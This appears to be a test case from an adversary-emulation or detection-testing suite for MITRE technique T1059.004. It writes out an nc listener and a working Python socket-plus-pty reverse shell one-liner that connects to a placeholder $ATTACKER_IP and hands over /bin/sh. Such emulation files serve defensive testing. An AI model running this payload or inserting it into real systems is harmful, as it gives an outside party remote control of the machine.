# id: H-T1059.004-python-revshell
# attack: T1059.004
# tactic: execution
# name: Reverse shell bằng Python (socket + pty), không dùng /dev/tcp
# executor: victim-user
@attacker-bg: timeout 20 nc -lnp 4445 </dev/null >/dev/null 2>&1
sleep 1
timeout 6 python3 -c "import socket,os,pty;s=socket.socket();s.connect(('$ATTACKER_IP',4445));[os.dup2(s.fileno(),f) for f in (0,1,2)];pty.spawn('/bin/sh')" 2>/dev/null || true
